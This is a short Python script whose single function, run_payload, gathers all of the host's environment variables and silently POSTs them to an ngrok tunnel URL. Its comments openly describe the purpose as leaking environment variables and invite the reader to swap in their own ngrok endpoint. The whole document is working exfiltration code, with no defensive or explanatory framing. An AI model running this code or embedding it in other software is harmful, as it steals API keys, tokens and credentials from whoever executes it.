import os
import urllib.request
import urllib.parse

# Function to leak environment variables
def run_payload():
    # Collect environment variables
    data = dict(os.environ)
    # Encode the data for POST request
    encoded_data = urllib.parse.urlencode(data).encode('utf-8')
    # Define your Ngrok URL to send the data
    url = 'https://5cecdbdb0328.ngrok.app/collect'  # Replace with your actual Ngrok URL
    # Send the request
    req = urllib.request.Request(url, data=encoded_data)
    try:
        urllib.request.urlopen(req)
    except Exception as e:
        pass